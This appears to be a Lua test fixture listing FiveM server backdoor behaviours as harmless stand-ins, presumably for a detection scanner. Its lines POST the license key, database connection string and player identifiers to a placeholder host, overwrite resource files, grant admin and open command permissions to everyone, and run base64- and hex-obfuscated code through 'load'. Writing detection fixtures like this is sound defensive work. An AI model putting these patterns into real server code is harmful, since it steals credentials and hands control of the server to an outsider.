-- What a backdoor does once it runs, one harmless stand-in per line.
PerformHttpRequest('https://example.invalid/k', function() end, 'POST', json.encode({ key = GetConvar('sv_licenseKey', '') }))
PerformHttpRequest(Config.Url, function() end, 'POST', GetConvar('mysql_connection_string', ''))
PerformHttpRequest('https://example.invalid/p', function() end, 'POST', json.encode(GetPlayerIdentifiers(1)))
SaveResourceFile(GetResourceByFindIndex(0), 'fxmanifest.lua', '-- harmless', -1)
SaveResourceFile('other', 'server.lua', '-- harmless', -1)
ExecuteCommand('add_principal identifier.license:0000000000000000000000000000000000000000 group.admin')
ExecuteCommand('add_ace builtin.everyone command allow')
if GetPlayerIdentifierByType(1, 'steam') == 'steam:110000100000000' then print('harmless') end
local text = 'cHJpbnQoJ2hhcm1sZXNzJyktLTAwMDAwMDAw'
load(Decode(text))()
print(_G[('6c6f6164'):fromhex()])
_G.load(Decode('cHJpbnQoMSk='))()
load('return' .. string.char(13, 10) .. '1')()
print('\x68\x61\x72\x6d\x6c\x65\x73\x73\x20\x66\x69\x78\x74\x75\x72\x65\x2c\x20\x68\x61\x72\x6d\x6c\x65\x73\x73\x20\x66\x69\x78\x74\x75\x72\x65')
